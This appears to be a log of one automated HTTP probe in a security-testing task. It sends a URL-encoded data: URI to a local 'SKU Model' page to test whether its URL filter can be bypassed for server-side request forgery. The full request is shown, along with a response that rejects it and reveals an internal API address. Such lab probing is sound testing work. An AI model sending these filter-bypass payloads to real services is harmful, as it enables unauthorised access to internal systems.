# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-5
- **Identifier**: probe_sku_url_proxy_bypass_dat
- **Call ID**: 3EecQOl2iXhbNaEDJSbJ1DquLRy

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPHN2PjEyMzwlMkZzdj4%3D
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (327 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 77
Content-Type: application/x-www-form-urlencoded

url=data%253A%252F%252Ftext%252Fplain%253Bbase64%252CPHN2PjEyMzwlMkZzdj4%253D
[info] remote 127.0.0.1:8081 is open
[info] dns: 183ns, connect: 259.625µs, server: 25.297979ms, total: 26.498973ms
[info] response: HTTP/1.1 200 OK (body size: 604)
[info] request packet [size:327] saved to /home/djx/yakit-projects/temp/http-request-3221090155.txt
[info] response packet [size:802] saved to /home/djx/yakit-projects/temp/http-response-3062587722.txt
[info] response packet (802 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 03:07:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 604

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPHN2PjEyMzwlMkZzdj4%3D" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
